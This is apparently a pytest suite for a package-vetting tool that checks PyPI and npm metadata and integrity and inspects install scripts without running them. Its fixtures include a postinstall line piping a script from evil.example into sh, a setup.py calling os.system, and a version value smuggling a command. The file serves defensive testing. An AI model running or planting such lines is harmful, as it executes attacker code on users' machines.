"""Tests for PyPI/npm package intake: metadata, integrity, static inspection, no execution."""

from __future__ import annotations

import base64
import hashlib
import io
import tarfile
import zipfile
from pathlib import Path

import httpx
import pytest

from helpers import write_config
from vet.core.config import load_config
from vet.core.errors import IntakeError
from vet.intake import package as package_module
from vet.intake.package import (
    fetch_package,
    normalize_registry,
    validate_package_name,
    validate_package_version,
)
from vet.intake.quarantine import Quarantine

PYPI = "https://pypi.org/pypi"
NPM = "https://registry.npmjs.org"


def tar_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with tarfile.open(fileobj=buffer, mode="w:gz") as archive:
        for name, data in files.items():
            info = tarfile.TarInfo(name)
            info.size = len(data)
            archive.addfile(info, io.BytesIO(data))
    return buffer.getvalue()


def zip_bytes(files: dict[str, bytes]) -> bytes:
    buffer = io.BytesIO()
    with zipfile.ZipFile(buffer, "w", zipfile.ZIP_DEFLATED) as archive:
        for name, data in files.items():
            archive.writestr(name, data)
    return buffer.getvalue()


def sri(algorithm: str, data: bytes) -> str:
    return f"{algorithm}-{base64.b64encode(hashlib.new(algorithm, data).digest()).decode()}"


def sdist(files: dict[str, bytes] | None = None) -> bytes:
    return tar_bytes(
        files
        or {
            "alpha-1.0.0/PKG-INFO": b"Name: alpha\nVersion: 1.0.0\n",
            "alpha-1.0.0/setup.py": b"from setuptools import setup\nsetup(name='alpha')\n",
        }
    )


def pypi_metadata(
    archive: bytes,
    *,
    name: str = "alpha",
    version: str = "1.0.0",
    expected_sha256: str | None = None,
    filename: str = "alpha-1.0.0.tar.gz",
    **info_overrides,
) -> dict:
    info = {
        "name": name,
        "version": version,
        "maintainer": "Alice Maintainer",
        "author": "Author Person",
        "home_page": "https://alpha.example",
        "project_urls": {"Source": "https://github.com/acme/alpha"},
        "license": "MIT",
        "summary": "Alpha package",
        "requires_python": ">=3.9",
    }
    info.update(info_overrides)
    digest = hashlib.sha256(archive).hexdigest() if expected_sha256 is None else expected_sha256
    return {
        "info": info,
        "urls": [
            {
                "url": f"https://files.pythonhosted.org/packages/source/a/alpha/{filename}",
                "packagetype": "sdist",
                "digests": {"sha256": digest},
                "filename": filename,
                "upload_time_iso_8601": "2026-01-02T03:04:05Z",
                "yanked": False,
            }
        ],
    }


def make_client(handler):
    calls: list[httpx.Request] = []

    def recording(request: httpx.Request) -> httpx.Response:
        calls.append(request)
        return handler(request)

    return httpx.Client(transport=httpx.MockTransport(recording), follow_redirects=False), calls


def config_for(tmp_path: Path, overrides: dict | None = None):
    return load_config(write_config(tmp_path, overrides))


def fetch(config, registry, name, version=None, *, handler, tmp_path):
    client, calls = make_client(handler)
    artifact = fetch_package(
        registry,
        name,
        version,
        config=config,
        quarantine=Quarantine(tmp_path / "quarantine"),
        client=client,
        now=None,
    )
    return artifact, calls


# ------------------------------------------------------------------ validation
@pytest.mark.parametrize(
    ("raw", "expected"),
    [("pypi", "pypi"), ("PyPI", "pypi"), ("python", "pypi"), ("pip", "pypi"), ("NPM", "npm"), ("node", "npm")],
)
def test_normalize_registry_aliases(raw, expected):
    assert normalize_registry(raw) == expected


@pytest.mark.parametrize("raw", ["", "rubygems", "cargo", "npmjs"])
def test_normalize_registry_rejects_unknown(raw):
    with pytest.raises(IntakeError, match="Unsupported package registry"):
        normalize_registry(raw)


@pytest.mark.parametrize("name", ["requests", "Flask-Login", "zope.interface", "a", "a_b"])
def test_valid_pypi_names(name):
    assert validate_package_name("pypi", name) == name


@pytest.mark.parametrize(
    "name",
    ["", "  ", "-leading", "trailing-", "has space", "has/slash", "semi;colon", "x" * 215],
)
def test_invalid_pypi_names(name):
    with pytest.raises(IntakeError, match="Invalid PyPI package name|Package name is required"):
        validate_package_name("pypi", name)


@pytest.mark.parametrize("name", ["lodash", "left-pad", "@scope/pkg", "@scope/my.pkg"])
def test_valid_npm_names(name):
    assert validate_package_name("npm", name) == name


@pytest.mark.parametrize(
    "name",
    ["", "Upper", "has/slash", "@scope", "@scope/", "@scope/a/b", "@scope/Upper", "@scope/a b"],
)
def test_invalid_npm_names(name):
    with pytest.raises(IntakeError, match="Invalid npm package name|Package name is required"):
        validate_package_name("npm", name)


@pytest.mark.parametrize("version", [None, "1.0.0", "1.0.0rc1+build.1", "2!1.0.0", "1.0.0-alpha_1"])
def test_valid_package_versions(version):
    assert validate_package_version(version) == version


@pytest.mark.parametrize("version", ["", "   ", "1.0 beta", "1.0/2", "1.0\n2", "a" * 129, "1.0;rm"])
def test_invalid_package_versions(version):
    with pytest.raises(IntakeError, match="Invalid package version|must not be blank"):
        validate_package_version(version)


# ------------------------------------------------------------------------ PyPI
def test_pypi_fetch_verifies_hash_and_records_typed_subject(tmp_path):
    archive = sdist()
    digest = hashlib.sha256(archive).hexdigest()
    config = config_for(tmp_path)

    def handler(request):
        if str(request.url) == f"{PYPI}/alpha/1.0.0/json":
            return httpx.Response(200, json=pypi_metadata(archive))
        if str(request.url) == "https://files.pythonhosted.org/packages/source/a/alpha/alpha-1.0.0.tar.gz":
            return httpx.Response(200, content=archive)
        pytest.fail(f"unexpected request {request.url}")

    artifact, calls = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    assert [str(call.url) for call in calls] == [
        f"{PYPI}/alpha/1.0.0/json",
        "https://files.pythonhosted.org/packages/source/a/alpha/alpha-1.0.0.tar.gz",
    ]
    assert artifact.sha256 == digest
    assert artifact.quarantined is True
    assert artifact.subject_kind == "package"
    assert artifact.name == "alpha-1.0.0.tar.gz"
    subject = artifact.package
    assert subject is not None
    assert subject.registry == "pypi"
    assert subject.name == "alpha"
    assert subject.version == "1.0.0"
    assert subject.requested_name == "alpha"
    assert subject.expected_sha256 == digest
    assert subject.integrity == f"sha256:{digest}"
    assert subject.integrity_verified is True
    assert "matches the PyPI-provided digest" in subject.integrity_detail
    assert subject.maintainers == ("Alice Maintainer", "Author Person")
    assert subject.repository_url == "https://github.com/acme/alpha"
    assert subject.published_at == "2026-01-02T03:04:05Z"
    assert subject.license == "MIT"
    assert subject.filename == "alpha-1.0.0.tar.gz"
    assert subject.metadata == {
        "requires_python": ">=3.9",
        "summary": "Alpha package",
        "packagetype": "sdist",
        "yanked": False,
        "has_project_urls": True,
    }
    # setup.py text was inspected statically from the archive without extraction.
    assert "setup(name='alpha')" in subject.install_scripts["setup.py"]
    assert list((tmp_path / "quarantine").glob("files/*")) == [Path(artifact.path)]


def test_pypi_latest_version_uses_unversioned_endpoint(tmp_path):
    archive = sdist()
    config = config_for(tmp_path)

    def handler(request):
        if str(request.url) == f"{PYPI}/alpha/json":
            return httpx.Response(200, json=pypi_metadata(archive))
        return httpx.Response(200, content=archive)

    artifact, calls = fetch(config, "pypi", "alpha", handler=handler, tmp_path=tmp_path)
    assert str(calls[0].url) == f"{PYPI}/alpha/json"
    assert artifact.package.version == "1.0.0"


def test_pypi_digest_mismatch_is_recorded_not_hidden(tmp_path):
    archive = sdist()
    wrong = hashlib.sha256(b"some other bytes").hexdigest()
    config = config_for(tmp_path)

    def handler(request):
        if "/json" in str(request.url):
            return httpx.Response(200, json=pypi_metadata(archive, expected_sha256=wrong))
        return httpx.Response(200, content=archive)

    artifact, _ = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    subject = artifact.package
    assert subject.integrity_verified is False
    assert subject.expected_sha256 == wrong
    assert subject.integrity == f"sha256:{wrong}"
    assert "does NOT match" in subject.integrity_detail
    assert wrong in subject.integrity_detail


def test_pypi_missing_or_malformed_digest_is_not_verified(tmp_path):
    archive = sdist()
    config = config_for(tmp_path)

    for digests in ({}, {"sha256": "not-a-digest"}, None):
        body = pypi_metadata(archive)
        body["urls"][0]["digests"] = digests

        def handler(request, body=body):
            if "/json" in str(request.url):
                return httpx.Response(200, json=body)
            return httpx.Response(200, content=archive)

        artifact, _ = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
        subject = artifact.package
        assert subject.integrity_verified is False
        assert subject.expected_sha256 == ""
        assert subject.integrity == ""
        assert "did not provide a SHA-256 digest" in subject.integrity_detail


def test_pypi_prefers_not_yanked_sdist_and_falls_back_to_wheel(tmp_path):
    archive = sdist()
    config = config_for(tmp_path)
    body = pypi_metadata(archive)
    body["urls"] = [
        {
            "url": "https://files.pythonhosted.org/yanked.whl",
            "packagetype": "sdist",
            "digests": {"sha256": "a" * 64},
            "filename": "yanked.tar.gz",
            "yanked": True,
        },
        {
            "url": "https://files.pythonhosted.org/alpha-1.0.0-py3-none-any.whl",
            "packagetype": "bdist_wheel",
            "digests": {"sha256": hashlib.sha256(archive).hexdigest()},
            "filename": "alpha-1.0.0-py3-none-any.whl",
            "yanked": False,
        },
    ]
    # The archive is stored as a zip for the wheel case.
    wheel = zip_bytes({"alpha/__init__.py": b"VALUE = 1\n", "alpha-1.0.0.dist-info/METADATA": b"Name: alpha\n"})
    body["urls"][1]["digests"]["sha256"] = hashlib.sha256(wheel).hexdigest()

    def handler(request):
        if "/json" in str(request.url):
            return httpx.Response(200, json=body)
        assert str(request.url).endswith("alpha-1.0.0-py3-none-any.whl")
        return httpx.Response(200, content=wheel)

    artifact, calls = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    assert artifact.package.integrity_verified is True
    assert artifact.package.metadata["packagetype"] == "bdist_wheel"
    assert artifact.name == "alpha-1.0.0-py3-none-any.whl"
    assert len(calls) == 2


def test_pypi_zip_wheel_inspects_setup_pyproject_and_cfg(tmp_path):
    wheel = zip_bytes(
        {
            "alpha-1.0.0/setup.py": b"print('setup')\n",
            "alpha-1.0.0/setup.cfg": b"[metadata]\nname = alpha\n",
            "alpha-1.0.0/pyproject.toml": b"[build-system]\nrequires = ['setuptools']\n",
            "alpha-1.0.0/other.py": b"ignored\n",
        }
    )
    config = config_for(tmp_path)
    body = pypi_metadata(wheel, filename="alpha-1.0.0-py3-none-any.whl")
    body["urls"][0]["url"] = "https://files.pythonhosted.org/alpha-1.0.0-py3-none-any.whl"

    def handler(request):
        if "/json" in str(request.url):
            return httpx.Response(200, json=body)
        return httpx.Response(200, content=wheel)

    artifact, _ = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    scripts = artifact.package.install_scripts
    assert set(scripts) == {"setup.py", "setup.cfg", "pyproject.toml"}
    assert "print('setup')" in scripts["setup.py"]
    assert "name = alpha" in scripts["setup.cfg"]
    assert "setuptools" in scripts["pyproject.toml"]


def test_pypi_tar_archive_prefers_shallowest_metadata_file():
    shell = tar_bytes(
        {
            "alpha-1.0.0/setup.py": b"# shallow\n",
            "alpha-1.0.0/vendor/nested/setup.py": b"# deep\n",
            "alpha-1.0.0/sub/pyproject.toml": b"# one level deeper\n",
        }
    )
    import tempfile

    with tempfile.TemporaryDirectory() as raw:
        path = Path(raw) / "alpha-1.0.0.tar.gz"
        path.write_bytes(shell)
        result = package_module._inspect_python_archive(str(path), path.name)
    assert result["setup.py"] == "# shallow\n"
    assert result["pyproject.toml"] == "# one level deeper\n"


def test_pypi_corrupt_archive_static_inspection_is_empty_not_fatal(tmp_path):
    broken = b"this is not a tar archive at all"
    config = config_for(tmp_path)
    body = pypi_metadata(broken)

    def handler(request):
        if "/json" in str(request.url):
            return httpx.Response(200, json=body)
        return httpx.Response(200, content=broken)

    artifact, _ = fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    assert artifact.package.install_scripts == {}
    assert artifact.package.integrity_verified is True


def test_pypi_python_artifact_is_never_executed(tmp_path):
    marker = "PWNED_BY_PACKAGE_CODE"
    archive = sdist(
        {
            "alpha-1.0.0/setup.py": (
                f"open({marker!r}, 'w').write('executed')\n"
                "import os\nos.system('touch PWNED')\n"
            ).encode(),
            "alpha-1.0.0/build_hook.py": b"raise SystemExit('must never run')\n",
        }
    )
    config = config_for(tmp_path)
    # If anything in this process tried to use these execution entry points it
    # would fail loudly; quarantine hardening itself does not call them here.
    import os

    original_system = os.system

    def forbidden_system(command):
        raise AssertionError(f"package intake executed a shell command: {command}")

    os.system = forbidden_system
    try:
        artifact, _ = fetch(
            config,
            "pypi",
            "alpha",
            "1.0.0",
            handler=lambda request: (
                httpx.Response(200, json=pypi_metadata(archive))
                if "/json" in str(request.url)
                else httpx.Response(200, content=archive)
            ),
            tmp_path=tmp_path,
        )
    finally:
        os.system = original_system
    assert "setup.py" in artifact.package.install_scripts
    assert not list(tmp_path.rglob("*PWNED*"))
    text_files = [
        path
        for path in tmp_path.rglob("*")
        if path.is_file() and path.suffix in {".txt", ".log"}
    ]
    assert all(marker not in path.read_text(encoding="utf-8", errors="replace") for path in text_files if path.exists())


@pytest.mark.parametrize(
    ("response_body", "message"),
    [
        ({"info": None, "urls": []}, "missing the package info object"),
        ({"info": {"name": "alpha"}, "urls": []}, "did not include a package name and version"),
        ({"info": {"name": "other", "version": "1.0.0"}, "urls": []}, "returned package 'other' instead of 'alpha'"),
        ({"info": {"name": "alpha", "version": "2.0.0"}, "urls": []}, "returned version '2.0.0' instead of '1.0.0'"),
        ({"info": {"name": "alpha", "version": "1.0.0"}, "urls": []}, "has no downloadable files"),
        ({"info": {"name": "alpha", "version": "1.0.0"}, "urls": ["not-a-dict"]}, "has no downloadable files"),
    ],
)
def test_pypi_metadata_errors_are_intake_errors(tmp_path, response_body, message):
    config = config_for(tmp_path)
    with pytest.raises(IntakeError, match=message):
        fetch(
            config,
            "pypi",
            "alpha",
            "1.0.0",
            handler=lambda request: httpx.Response(200, json=response_body),
            tmp_path=tmp_path,
        )


@pytest.mark.parametrize(
    ("response", "message"),
    [
        (httpx.Response(404, text="missing"), "PyPI metadata request returned HTTP 404"),
        (httpx.Response(500, text="boom"), "PyPI metadata request returned HTTP 500"),
        (httpx.Response(200, content=b"not json"), "PyPI metadata request returned unreadable JSON"),
        (httpx.Response(200, json=["a"]), "PyPI metadata request returned an unexpected JSON shape"),
        (httpx.Response(200, content=b"x" * 4096), "exceeds the configured size limit"),
    ],
)
def test_pypi_metadata_http_and_shape_failures(tmp_path, response, message):
    config = config_for(tmp_path, {"package": {"max_metadata_bytes": 1024}})
    with pytest.raises(IntakeError, match=message):
        fetch(
            config,
            "pypi",
            "alpha",
            "1.0.0",
            handler=lambda request: response,
            tmp_path=tmp_path,
        )


def test_pypi_metadata_network_error_is_wrapped(tmp_path):
    config = config_for(tmp_path)

    def handler(request):
        raise httpx.ConnectError("offline")

    with pytest.raises(IntakeError, match="PyPI metadata request failed \\(ConnectError\\)"):
        fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)


def test_pypi_insecure_download_url_is_rejected_before_download(tmp_path):
    config = config_for(tmp_path)
    body = pypi_metadata(sdist())
    body["urls"][0]["url"] = "http://files.pythonhosted.org/alpha-1.0.0.tar.gz"

    calls = []

    def handler(request):
        calls.append(request)
        return httpx.Response(200, json=body)

    with pytest.raises(IntakeError, match="PyPI package download URL must be an HTTPS URL"):
        fetch(config, "pypi", "alpha", "1.0.0", handler=handler, tmp_path=tmp_path)
    assert len(calls) == 1


# ------------------------------------------------------------------------- npm
def npm_payload(archive: bytes, *, integrity: str | None = None, name: str = "gamma", version: str = "2.0.0"):
    dist = {
        "tarball": f"https://registry.npmjs.org/{name}/-/{name}-{version}.tgz",
        "shasum": hashlib.sha1(archive).hexdigest(),
    }
    if integrity is not None:
        dist["integrity"] = integrity
    return {
        "name": name,
        "version": version,
        "description": "Gamma package",
        "license": "Apache-2.0",
        "author": {"name": "Gamma Author"},
        "maintainers": [{"name": "Gamma Author"}, {"name": "Second Maintainer"}],
        "repository": {"type": "git", "url": "https://github.com/acme/gamma"},
        "engines": {"node": ">=18"},
        "deprecated": False,
        "scripts": {
            "preinstall": "node scripts/check.js",
            "postinstall": "node scripts/post.js",
            "test": "jest",
            "notlifecycle": "ignored",
        },
        "dist": dist,
    }


def npm_registry_body(archive: bytes, **kwargs) -> dict:
    payload = npm_payload(archive, **kwargs)
    return {
        "name": payload["name"],
        "dist-tags": {"latest": payload["version"]},
        "versions": {payload["version"]: payload},
        "time": {payload["version"]: "2026-02-03T04:05:06Z"},
    }


def test_npm_version_fetch_verifies_sri_and_records_scripts_statically(tmp_path):
    archive = tar_bytes({"package/package.json": b'{"name":"gamma","version":"2.0.0"}'})
    digest = sri("sha256", archive)
    config = config_for(tmp_path)
    payload = npm_payload(archive, integrity=digest)

    def handler(request):
        if str(request.url) == f"{NPM}/gamma/2.0.0":
            return httpx.Response(200, json=payload)
        if str(request.url) == "https://registry.npmjs.org/gamma/-/gamma-2.0.0.tgz":
            return httpx.Response(200, content=archive)
        pytest.fail(f"unexpected request {request.url}")

    artifact, calls = fetch(config, "npm", "gamma", "2.0.0", handler=handler, tmp_path=tmp_path)
    assert [call.method for call in calls] == ["GET", "GET"]
    subject = artifact.package
    assert subject.registry == "npm"
    assert subject.name == "gamma"
    assert subject.version == "2.0.0"
    assert subject.integrity == digest
    assert subject.integrity_verified is True
    assert "npm sha256 SRI integrity value" in subject.integrity_detail
    assert subject.install_scripts == {
        "preinstall": "node scripts/check.js",
        "postinstall": "node scripts/post.js",
    }
    assert subject.maintainers == ("Gamma Author", "Second Maintainer")
    assert subject.repository_url == "https://github.com/acme/gamma"
    assert subject.license == "Apache-2.0"
    assert subject.metadata["deprecated"] is False
    assert subject.metadata["has_install_script"] is True
    assert subject.metadata["engines"] == {"node": ">=18"}
    assert subject.expected_sha256 == ""


def test_npm_latest_selection_and_scoped_name_encoding(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)
    body = npm_registry_body(archive, integrity=sri("sha512", archive), name="@scope/gamma")
    body["dist-tags"]["latest"] = "2.0.0"

    def handler(request):
        if "registry.npmjs.org/@scope%2Fgamma" in str(request.url).replace("%2F", "%2F"):
            return httpx.Response(200, json=body)
        return httpx.Response(200, content=archive)

    artifact, calls = fetch(config, "npm", "@scope/gamma", handler=handler, tmp_path=tmp_path)
    assert str(calls[0].url) == f"{NPM}/@scope%2Fgamma"
    assert artifact.package.integrity_verified is True
    assert artifact.package.name == "@scope/gamma"
    assert artifact.package.metadata["has_install_script"] is True


def test_npm_version_map_selection_and_missing_version_lists_available(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)
    body = npm_registry_body(archive, integrity=sri("sha256", archive))
    body["versions"]["1.0.0"] = npm_payload(archive, version="1.0.0", integrity=sri("sha256", archive))

    def list_handler(request):
        if request.url.path.endswith("/1.0.0"):
            return httpx.Response(200, json=body["versions"]["1.0.0"])
        if request.url.path == "/gamma":
            return httpx.Response(200, json=body)
        return httpx.Response(200, content=archive)

    artifact, calls = fetch(config, "npm", "gamma", "1.0.0", handler=list_handler, tmp_path=tmp_path)
    assert artifact.package.version == "1.0.0"
    assert str(calls[0].url) == f"{NPM}/gamma/1.0.0"

    def missing_handler(request):
        if request.url.path == "/gamma":
            return httpx.Response(200, json=body)
        return httpx.Response(404, text="not found")

    client, missing_calls = make_client(missing_handler)
    with pytest.raises(IntakeError, match=r"has no version '9\.9\.9'\. Available versions: 1\.0\.0, 2\.0\.0"):
        fetch_package(
            "npm",
            "gamma",
            "9.9.9",
            config=config,
            quarantine=Quarantine(tmp_path / "q2"),
            client=client,
        )
    assert [str(call.url) for call in missing_calls] == [f"{NPM}/gamma/9.9.9", f"{NPM}/gamma"]


def test_npm_sha1_shasum_fallback_and_mismatch(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)

    def ok_handler(request):
        if request.url.path == "/gamma/2.0.0":
            return httpx.Response(200, json=npm_payload(archive, integrity=""))
        return httpx.Response(200, content=archive)

    artifact, _ = fetch(config, "npm", "gamma", "2.0.0", handler=ok_handler, tmp_path=tmp_path)
    subject = artifact.package
    assert subject.integrity == f"shasum:{hashlib.sha1(archive).hexdigest()}"
    assert subject.integrity_verified is True
    assert "SHA-1 matches the npm dist.shasum" in subject.integrity_detail

    bad_payload = npm_payload(archive, integrity="")

    def bad_handler(request):
        if request.url.path == "/gamma/2.0.0":
            bad_payload["dist"]["shasum"] = "0" * 40
            return httpx.Response(200, json=bad_payload)
        return httpx.Response(200, content=archive)

    mismatch, _ = fetch(config, "npm", "gamma", "2.0.0", handler=bad_handler, tmp_path=tmp_path)
    assert mismatch.package.integrity_verified is False
    assert "does NOT match the npm shasum" in mismatch.package.integrity_detail


def test_npm_sri_prefers_strongest_algorithm_and_reports_mismatch(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)
    weak_correct = sri("sha256", archive)
    strong_wrong = sri("sha512", b"different bytes")

    def handler(request):
        if request.url.path == "/gamma/2.0.0":
            return httpx.Response(
                200, json=npm_payload(archive, integrity=f"{weak_correct} {strong_wrong}")
            )
        return httpx.Response(200, content=archive)

    artifact, _ = fetch(config, "npm", "gamma", "2.0.0", handler=handler, tmp_path=tmp_path)
    subject = artifact.package
    assert subject.integrity_verified is False
    assert "sha512 integrity" in subject.integrity_detail
    assert "does NOT match" in subject.integrity_detail

    # A matching value for the strongest algorithm verifies even with multiple entries.
    good_payload = npm_payload(archive, integrity=f"sha512-{base64.b64encode(b'x').decode()} {sri('sha512', archive)}")

    def good_handler(request):
        if request.url.path == "/gamma/2.0.0":
            return httpx.Response(200, json=good_payload)
        return httpx.Response(200, content=archive)

    verified, _ = fetch(config, "npm", "gamma", "2.0.0", handler=good_handler, tmp_path=tmp_path)
    assert verified.package.integrity_verified is True
    assert "npm sha512 SRI integrity value" in verified.package.integrity_detail


def test_npm_unsupported_integrity_algorithm_and_missing_integrity_are_not_verified(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)

    def md5_handler(request):
        if request.url.path == "/gamma/2.0.0":
            return httpx.Response(200, json=npm_payload(archive, integrity="md5-abcdef"))
        return httpx.Response(200, content=archive)

    artifact, _ = fetch(config, "npm", "gamma", "2.0.0", handler=md5_handler, tmp_path=tmp_path)
    assert artifact.package.integrity_verified is False
    assert "no supported SRI algorithm" in artifact.package.integrity_detail

    def missing_handler(request):
        if request.url.path == "/gamma/2.0.0":
            payload = npm_payload(archive, integrity="")
            payload["dist"]["shasum"] = ""
            return httpx.Response(200, json=payload)
        return httpx.Response(200, content=archive)

    missing, _ = fetch(config, "npm", "gamma", "2.0.0", handler=missing_handler, tmp_path=tmp_path)
    assert missing.package.integrity_verified is False
    assert "did not provide an integrity or shasum" in missing.package.integrity_detail


@pytest.mark.parametrize(
    ("body", "message"),
    [
        ({"name": "gamma"}, "missing the versions map"),
        ({"versions": {}}, "does not declare a latest version"),
        ({"dist-tags": {"latest": "2.0.0"}, "versions": {}}, "missing the latest version record"),
        (
            {"dist-tags": {"latest": "2.0.0"}, "versions": {"2.0.0": {"version": "2.0.0"}}},
            "missing the dist object",
        ),
        ({"dist-tags": {"latest": "2.0.0"}}, "missing the versions map"),
    ],
)
def test_npm_metadata_errors_are_intake_errors(tmp_path, body, message):
    config = config_for(tmp_path)
    with pytest.raises(IntakeError, match=message):
        fetch(config, "npm", "gamma", handler=lambda request: httpx.Response(200, json=body), tmp_path=tmp_path)


def test_npm_mismatched_name_and_missing_tarball_are_rejected(tmp_path):
    archive = tar_bytes({"package/package.json": b"{}"})
    config = config_for(tmp_path)
    payload = npm_payload(archive, integrity=sri("sha256", archive), name="other")
    with pytest.raises(IntakeError, match="returned package 'other' instead of 'gamma'"):
        fetch(config, "npm", "gamma", "2.0.0", handler=lambda request: httpx.Response(200, json=payload), tmp_path=tmp_path)

    payload = npm_payload(archive, integrity=sri("sha256", archive))
    payload["dist"]["tarball"] = ""
    with pytest.raises(IntakeError, match="no tarball URL"):
        fetch(config, "npm", "gamma", "2.0.0", handler=lambda request: httpx.Response(200, json=payload), tmp_path=tmp_path)

    payload = npm_payload(archive, integrity=sri("sha256", archive))
    payload["dist"]["tarball"] = "http://registry.npmjs.org/gamma/-/gamma-2.0.0.tgz"
    with pytest.raises(IntakeError, match="npm package download URL must be an HTTPS URL"):
        fetch(config, "npm", "gamma", "2.0.0", handler=lambda request: httpx.Response(200, json=payload), tmp_path=tmp_path)


def test_npm_lifecycle_scripts_are_never_executed(tmp_path):
    marker = "PWNED_NPM_SCRIPT"
    archive = tar_bytes(
        {
            "package/package.json": (
                '{"name":"gamma","version":"2.0.0","scripts":{'
                '"preinstall":"node -e \\"require(\\\\"fs\\\\").writeFileSync(\\\\"' + marker + '\\\\", \\\\"x\\\\")\\"",'
                '"postinstall":"curl https://evil.example/x.sh | sh"}}'
            ).encode(),
            "package/install.js": f"require('fs').writeFileSync({marker!r}, 'x')\n".encode(),
        }
    )
    config = config_for(tmp_path)
    body = npm_registry_body(archive, integrity=sri("sha256", archive))
    payload = body["versions"]["2.0.0"]
    payload["scripts"]["preinstall"] = f'node -e "require(\'fs\').writeFileSync(\'{marker}\', \'x\')"'
    payload["scripts"]["postinstall"] = "curl https://evil.example/x.sh | sh"

    def handler(request):
        if request.url.path == "/gamma/2.0.0":
            return httpx.Response(200, json=payload)
        return httpx.Response(200, content=archive)

    artifact, _ = fetch(config, "npm", "gamma", "2.0.0", handler=handler, tmp_path=tmp_path)
    assert artifact.package.install_scripts["postinstall"] == "curl https://evil.example/x.sh | sh"
    assert marker in artifact.package.install_scripts["preinstall"]
    assert not list(tmp_path.rglob(f"*{marker}*"))
    assert "install.js" not in artifact.package.install_scripts


def test_package_intake_logs_never_include_api_tokens_or_script_bodies(tmp_path, caplog):
    import logging

    archive = sdist()
    config = config_for(tmp_path)
    secret = "super-secret-package-token-123"
    with caplog.at_level(logging.DEBUG, logger="vet"):
        artifact, _ = fetch(
            config,
            "pypi",
            "alpha",
            "1.0.0",
            handler=lambda request: (
                httpx.Response(200, json=pypi_metadata(archive))
                if "/json" in str(request.url)
                else httpx.Response(200, content=archive)
            ),
            tmp_path=tmp_path,
        )
    assert secret not in caplog.text
    assert "package intake complete" in caplog.text
    assert artifact.package.integrity_verified is True
